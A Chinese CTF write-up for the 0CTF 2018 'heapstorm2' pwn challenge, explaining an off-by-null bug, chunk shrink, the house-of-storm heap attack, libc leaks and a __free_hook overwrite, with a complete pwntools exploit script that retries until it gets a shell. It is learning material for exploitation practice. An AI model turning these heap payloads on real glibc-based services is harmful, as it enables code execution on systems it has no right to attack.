# 11 · 0ctf_2018_heapstorm2 —— chunk shrink + house of storm

> 来源：0CTF/TCTF 2018 **Quals**（785 分，全场 pwn 最高分档）
> 保护：PIE / NX / **Full RELRO** / Canary；**fastbin 被 `mallopt(M_MXFAST, 0)` 关闭**
> glibc：2.23
> 考点：off-by-null → chunk shrink 造两次重叠 → largebin attack + unsorted bin attack = **house of storm** → 改菜单数组 → 任意读 → `__free_hook = system`

## 程序结构

- 菜单：`1 add / 2 update / 3 delete / 4 show / 5 exit`
- 数组在**固定 mmap 地址** `0x13370000 + 0x800 = 0x13370800`（不受 PIE 影响）：

```
0x13370800  key_ptr      ← 存 ptr 时 XOR
0x13370808  key_size     ← 存 size 时 XOR
0x13370810  perm1        ┐ show 校验 perm1 ^ perm2 == 0x13377331
0x13370818  perm2        ┘
0x13370820  chunks[0].ptr / 0x28 size … 共 16 组
```

- `add(size)`：循环找第一个 `解码后 size == 0` 的槽，`calloc(size,1)`，size 范围 `(12, 4096]`；
- `update(idx)`：`read(ptr, len)` 后 `strcpy(ptr+len, "HEAPSTORM_II")`；
- `show(idx)`：先校验 `perm1^perm2==0x13377331`，再按保存的 size 打印；
- `delete(idx)`：free + 清槽。

## 漏洞：off-by-null

`update` 长度上限是 `size - 12`，但 `strcpy` 固定写 **13 字节**（12 字符 + `\0`）。当 `len = size-12` 时，那个 `\0` 正好落在**下一块 size 的最低位**：

```
chunk1 size 0x511 → 0x500    （edit 小块 0x18 的相邻块）
```

## 打法（分两半）

### 前半：chunk shrink 造重叠

两组“小-大-小”：

```python
add(0x18); add(0x508); add(0x18)
edit(1, b'a'*0x4f0 + p64(0x500))   # 大块尾部埋假 prev_size
add(0x18); add(0x508); add(0x18)
edit(4, b'a'*0x4f0 + p64(0x500))
add(0x18)                          # 占位

delete(1)                          # 大块进 unsorted，清下一块 PREV_INUSE
edit(0, b'a'*0xc)                  # off-by-null：0x511 → 0x500
add(0x18); add(0x4d8)              # 从 0x500 切 0x20 + 0x4e0（chunk7）
delete(1); delete(2)               # 向后合并 0x530，把 chunk7 包住 → 重叠
add(0x38); add(0x4e8)              # 0x40 压住 chunk7 头；0x4f0 = U

delete(4); edit(3, b'a'*0xc)       # 第二次 shrink
add(0x18); add(0x4d8)              # 0x20 + 0x4e0 = chunk8
delete(4); delete(5)
add(0x48)                          # 只切 0x50，剩 0x4e0 = L（留在 unsorted）
```

关键不变式：

- `chunk7.user = U.chunk - 0x10` → `edit(7)` 能改 **U（unsorted）** 的 prev_size/size/fd/bk；
- `chunk8.user = L.chunk - 0x20` → `edit(8)` 能改 **L（largebin）** 的 prev_size/size/fd/bk/fd_nextsize/bk_nextsize；
- 第二次刻意只切 **0x50**（request 0x48）而不是 0x38：要留下 0x4e0 的 L，且让 **L(0x4e0) 与 U(0x4f0) 同 largebin 索引但大小不同**（等大时 largebin 插入会跳过 fd_nextsize 维护，攻击失效）；
- 2.23 的 free 不做 `chunksize == prev_size` 校验（2.29 才加），所以“按旧 prev_size 合并”能成立。

### 后半：house of storm

```python
delete(2); add(0x4e8); delete(2)   # L 挤进 largebin，U 留在 unsorted

ARRAY = 0x13370800
fake_chunk = ARRAY - 0x20          # 假 chunk 头；成功返回 ARRAY-0x10

edit(7, b'a'*0x10 + p64(0) + p64(0x4f1) + p64(0) + p64(fake_chunk))     # U.bk = fake
p  = b'a'*0x20 + p64(0) + p64(0x4e1) + p64(0) + p64(fake_chunk + 8)      # L.bk
p += p64(0) + p64(fake_chunk - 0x18 - 5)                                 # L.bk_nextsize
edit(8, p)

add(0x48)                          # malloc 返回假块 = 数组前 0x10
```

largebin 插入 U 时执行：

```c
victim->bk_nextsize = fwd->bk_nextsize;        // = fake-0x18-5
victim->bk_nextsize->fd_nextsize = victim;     // 写到 fake+3（错位 3 字节）
...
bck = fwd->bk;                                 // = fake+8
bck->fd = victim;                              // 写到 fake+0x18
```

- 写 1 落下 8 字节堆地址（`0x0000_56xx_...`），第 6 字节 `0x56` 落在 `fake_chunk.size` → `size = 0x56` → chunksize `0x50` + `IS_MMAPPED`/`NON_MAIN_ARENA`；
- 写 2 把 `fake_chunk.bk` 写成 victim（一块可写堆内存），unsorted 摘除时 `bck->fd = unsorted` 才不会崩。

然后 unsorted 每轮取到假块，`size(0x50) == nb(0x50)` → 精确命中，返回 **`0x13370800 - 0x10 = 0x133707f0`**。

### 拿到写能力之后

```python
# 覆盖数组头：key 清 0（裸地址）+ 过 show 校验 + slot0 指回数组
edit(2, p64(0)*5 + p64(0x13377331) + p64(ARRAY))

# 任意读泄 heap（读 largebin 写进 fake+3 的堆地址）
edit(0, p64(0)*3 + p64(0x13377331) + p64(ARRAY) + p64(0x1000) + p64(FAKE+3) + p64(8)); show(1)

# 泄 libc（读堆块的 fd → main_arena）
edit(0, ... + p64(heap+0x10) + p64(8)); show(1)
libc_base = leak - 0x3c4b78

# __free_hook = system
edit(0, p64(0)*4 + p64(ARRAY) + p64(0x1000) + p64(free_hook) + p64(20) + p64(ARRAY+0x48) + b'/bin/sh')
edit(1, p64(system))
delete(2)
```

## 概率问题

堆地址第 6 字节在 ASLR 下是 `0x55` 或 `0x56`：`0x55` 时 `IS_MMAPPED` 为 0，malloc 返回前的 `assert` 直接崩；只有 `0x56` 能过。**所以整份 exp 必须套重试循环**（单次失败不是写错）。

## exp（`HOST` 自己填）

```python
from pwn import *

context(arch='amd64', os='linux', log_level='info')

HOST = 'HOST'
PORT = 9999
FREE_HOOK = 0x3c67a8
SYSTEM    = 0x45390
LEAK_OFF  = 0x3c4b78


def alloc(size):
    p.sendlineafter(b'Command: ', b'1')
    p.sendlineafter(b'Size: ', str(size).encode())


def edit(index, content):
    p.sendlineafter(b'Command: ', b'2')
    p.sendlineafter(b'Index: ', str(index).encode())
    p.sendlineafter(b'Size: ', str(len(content)).encode())
    p.sendafter(b'Content: ', content)


def delete(index):
    p.sendlineafter(b'Command: ', b'3')
    p.sendlineafter(b'Index: ', str(index).encode())


def show(index):
    p.sendlineafter(b'Command: ', b'4')
    p.sendlineafter(b'Index: ', str(index).encode())


def run():
    global p
    p = remote(HOST, PORT)          # 本地：process('./0ctf_2018_heapstorm2')

    # 第一次 chunk shrink
    alloc(0x18); alloc(0x508); alloc(0x18)
    edit(1, b'a' * 0x4f0 + p64(0x500))
    alloc(0x18); alloc(0x508); alloc(0x18)
    edit(4, b'a' * 0x4f0 + p64(0x500))
    alloc(0x18)
    delete(1)
    edit(0, b'a' * 0xc)
    alloc(0x18); alloc(0x4d8)
    delete(1); delete(2)
    alloc(0x38); alloc(0x4e8)

    # 第二次 chunk shrink（留 0x4e0 = L 在 unsorted）
    delete(4)
    edit(3, b'a' * 0xc)
    alloc(0x18); alloc(0x4d8)
    delete(4); delete(5)
    alloc(0x48)

    # L 进 largebin，U 留 unsorted
    delete(2)
    alloc(0x4e8)
    delete(2)

    # largebin attack 打扮假块
    heaparray = 0x13370800
    fake_chunk = heaparray - 0x20
    edit(7, b'a' * 0x10 + p64(0) + p64(0x4f1) + p64(0) + p64(fake_chunk))
    payload  = b'a' * 0x20 + p64(0) + p64(0x4e1) + p64(0) + p64(fake_chunk + 8)
    payload += p64(0) + p64(fake_chunk - 0x18 - 5)
    edit(8, payload)

    # house of storm
    alloc(0x48)
    edit(2, p64(0) * 5 + p64(0x13377331) + p64(heaparray))

    # 泄 heap
    payload = p64(0) * 3 + p64(0x13377331) + p64(heaparray) + p64(0x1000)
    payload += p64(heaparray - 0x20 + 3) + p64(8)
    edit(0, payload)
    show(1)
    p.recvuntil(b']: ')
    chunk = u64(p.recv(8))

    # 泄 libc
    payload = p64(0) * 3 + p64(0x13377331) + p64(heaparray) + p64(0x1000)
    payload += p64(chunk + 0x10) + p64(8)
    edit(0, payload)
    show(1)
    p.recvuntil(b']: ')
    libc_base = u64(p.recv(8)) - LEAK_OFF

    # __free_hook = system
    free_hook = libc_base + FREE_HOOK
    system    = libc_base + SYSTEM
    payload  = p64(0) * 4 + p64(heaparray) + p64(0x1000) + p64(free_hook) + p64(8 + 12)
    payload += p64(heaparray + 0x48) + b'/bin/sh\x00'
    edit(0, payload)
    edit(1, p64(system))
    delete(2)

    p.interactive()


if __name__ == '__main__':
    for attempt in range(30):
        try:
            run()
            break
        except EOFError:
            log.warning('attempt %d: 0x55 分支崩了，重试' % attempt)
```

## 踩坑

1. `edit(7)` 改的是 **unsorted 的 U**，`edit(8)` 才是 **largebin 的 L**，两块不是同一块；
2. 空闲 chunk 元数据只有 `prev_size/size/fd/bk` 4 个 qword；`fd_nextsize/bk_nextsize` 是 largebin 专用，所以 `edit(7)` 写 4 个、`edit(8)` 写 6 个；
3. 假块不是数组：假块在 `0x133707e0`（size 0x50），user = `0x133707f0`，数组在 `0x13370800`，两者错位重叠 0x30 字节；
4. `0x13377331` 是 show 的权限魔数（`perm1^perm2`），不是地址，只有 show 校验；
5. 第二次 shrink 必须切 `0x50`（request 0x48）而不是 `0x40`（0x38）——要的是“剩下 0x4e0 且与 U 大小不同”，否则 largebin 等大分支会跳过 fd_nextsize 写入；
6. 必须重试（0x55/0x56）。
